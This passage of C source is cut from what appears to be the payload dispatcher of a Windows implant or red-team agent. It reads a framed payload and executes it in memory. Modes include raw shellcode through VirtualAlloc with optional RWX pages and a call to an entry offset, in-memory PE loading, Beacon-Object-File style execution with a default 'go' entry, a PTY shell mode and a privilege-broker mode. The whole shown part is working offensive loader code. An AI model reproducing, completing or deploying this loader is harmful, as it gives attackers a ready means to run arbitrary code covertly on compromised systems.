    if (hdr.mode == HLP_MODE_PRIV_BROKER) {
        return run_priv_broker();
    }

    if (hdr.payload_len == 0) {
        fprintf(stderr, "HLP_ERR:invalid_payload:empty payload\n");
        return HLP_EXIT_BAD_PAYLOAD;
    }
    uint8_t *payload = (uint8_t *)malloc(hdr.payload_len);
    if (!payload || read_exact(payload, hdr.payload_len) != 0) {
        free(payload);
        fprintf(stderr, "HLP_ERR:bad_frame:truncated payload\n");
        return HLP_EXIT_BAD_FRAME;
    }

    uint8_t *arg_buf = (uint8_t *)calloc(1, hdr.arg_len + 1u);
    if (!arg_buf || (hdr.arg_len > 0 && read_exact(arg_buf, hdr.arg_len) != 0)) {
        free(arg_buf);
        free(payload);
        fprintf(stderr, "HLP_ERR:bad_frame:truncated arg buffer\n");
        return HLP_EXIT_BAD_FRAME;
    }

    uint8_t *cmdline_buf = NULL;
    uint8_t *bof_entry_buf = NULL;
    uint8_t *bof_args_buf = NULL;

    if (hdr.version == HLP_VERSION_2) {
        if (hdr.cmdline_len > 0) {
            cmdline_buf = (uint8_t *)calloc(1, hdr.cmdline_len + 1u);
            if (!cmdline_buf || read_exact(cmdline_buf, hdr.cmdline_len) != 0) {
                free(cmdline_buf); free(arg_buf); free(payload);
                fprintf(stderr, "HLP_ERR:bad_frame:truncated cmdline\n");
                return HLP_EXIT_BAD_FRAME;
            }
        }
        if (hdr.bof_entry_len > 0) {
            bof_entry_buf = (uint8_t *)calloc(1, hdr.bof_entry_len + 1u);
            if (!bof_entry_buf || read_exact(bof_entry_buf, hdr.bof_entry_len) != 0) {
                free(bof_entry_buf); free(cmdline_buf); free(arg_buf); free(payload);
                fprintf(stderr, "HLP_ERR:bad_frame:truncated bof_entry\n");
                return HLP_EXIT_BAD_FRAME;
            }
        }
        if (hdr.bof_args_len > 0) {
            bof_args_buf = (uint8_t *)malloc(hdr.bof_args_len);
            if (!bof_args_buf || read_exact(bof_args_buf, hdr.bof_args_len) != 0) {
                free(bof_args_buf); free(bof_entry_buf); free(cmdline_buf); free(arg_buf); free(payload);
                fprintf(stderr, "HLP_ERR:bad_frame:truncated bof_args\n");
                return HLP_EXIT_BAD_FRAME;
            }
        }
    }

    int rc = 0;
    if (hdr.mode == HLP_MODE_SHELLCODE) {
        if (hdr.entry_offset >= hdr.payload_len) {
            fprintf(stderr, "HLP_ERR:invalid_payload:entry_offset out of bounds\n");
            rc = HLP_EXIT_BAD_PAYLOAD;
        } else {
            int allow_rwx = (hdr.sec_flags & HLP_SEC_ALLOW_RWX) != 0u;
            void *mem = VirtualAlloc(
                NULL,
                hdr.payload_len,
                MEM_RESERVE | MEM_COMMIT,
                allow_rwx ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE);
            if (!mem) {
                fprintf(stderr, "HLP_ERR:mem_protect:VirtualAlloc failed err=%lu\n", GetLastError());
                rc = HLP_EXIT_MEM_PROT;
            } else {
                memcpy(mem, payload, hdr.payload_len);
                FlushInstructionCache(GetCurrentProcess(), mem, hdr.payload_len);
                if (!allow_rwx) {
                    DWORD old_prot = 0;
                    if (!VirtualProtect(mem, hdr.payload_len, PAGE_EXECUTE_READ, &old_prot)) {
                        fprintf(stderr, "HLP_ERR:mem_protect:VirtualProtect RX failed err=%lu\n", GetLastError());
                        VirtualFree(mem, 0, MEM_RELEASE);
                        rc = HLP_EXIT_MEM_PROT;
                        goto out_cleanup;
                    }
                } else {
                    fprintf(stderr, "HLP_META:wx_degraded=1\n");
                }
                free(payload);
                payload = NULL;
                fflush(stdout);
                fflush(stderr);
                sc_fn_t entry = (sc_fn_t)((uintptr_t)((uint8_t *)mem + hdr.entry_offset));
                long sc_rc = entry((void *)arg_buf, (size_t)hdr.arg_len);
                fflush(stdout);
                fflush(stderr);
                VirtualFree(mem, 0, MEM_RELEASE);
                rc = (int)(sc_rc & 0xffL);
            }
        }
    } else if (hdr.mode == HLP_MODE_PE) {
        rc = run_pe(payload, hdr.payload_len, (const char *)arg_buf, (const char *)cmdline_buf, hdr.sec_flags);
    } else if (hdr.mode == HLP_MODE_BOF) {
        const char *ent = (bof_entry_buf && bof_entry_buf[0] != '\0') ? (const char *)bof_entry_buf : "go";
        const uint8_t *bargs = bof_args_buf ? bof_args_buf : (hdr.arg_len > 0 ? arg_buf : NULL);
        uint32_t bargs_len = bof_args_buf ? hdr.bof_args_len : hdr.arg_len;
        rc = run_bof(payload, hdr.payload_len, ent, bargs, bargs_len, hdr.sec_flags);
    } else if (hdr.mode == HLP_MODE_PTY) {
        rc = run_pty_windows(payload, hdr.payload_len);
    } else {
        fprintf(stderr, "HLP_ERR:bad_frame:unsupported mode %u\n", (unsigned)hdr.mode);
        rc = HLP_EXIT_BAD_FRAME;
    }

out_cleanup:
    free(bof_args_buf);
    free(bof_entry_buf);
    free(cmdline_buf);
    free(arg_buf);
    free(payload);
    return rc;
}
